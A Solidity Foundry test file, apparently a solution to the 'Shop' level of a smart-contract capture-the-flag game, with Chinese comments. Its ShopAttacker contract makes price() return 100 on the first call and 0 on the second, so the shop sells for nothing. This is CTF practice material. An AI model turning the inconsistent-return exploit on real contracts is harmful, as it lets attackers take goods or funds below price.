// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";
import {ShopFactory} from "../src/levels/ShopFactory.sol";
import {Shop} from "../src/levels/Shop.sol";

// view 函数只承诺"不写状态"，不承诺"两次调用结果一致"
// price() 读 Shop.isSold：第一次 false → 返回 100 通过判断；第二次 true → 返回 0
contract ShopAttacker {
    Shop public shop;

    constructor(Shop _shop) {
        shop = _shop;
    }

    function price() external view returns (uint256) {
        return shop.isSold() ? 0 : 100;
    }

    function buy() external {
        shop.buy();
    }
}

// Level 21: Shop
// buy() 两次调用 _buyer.price()：判断用第一次，赋值用第二次 → 状态依赖让两次结果不同
contract Level21_Shop_Test is Test {
    ShopFactory public factory;
    Shop public instance;

    function setUp() public {
        factory = new ShopFactory();
        instance = Shop(factory.createInstance(address(0)));
        assertEq(instance.price(), 100, "initial price should be 100");
    }

    function test_Solve() public {
        ShopAttacker attacker = new ShopAttacker(instance);
        attacker.buy();

        assertTrue(instance.isSold(), "shop should be sold");
        assertEq(instance.price(), 0, "price should be manipulated to 0");
        assertTrue(
            factory.validateInstance(payable(address(instance)), address(0)),
            "level 21 not cleared"
        );
    }
}
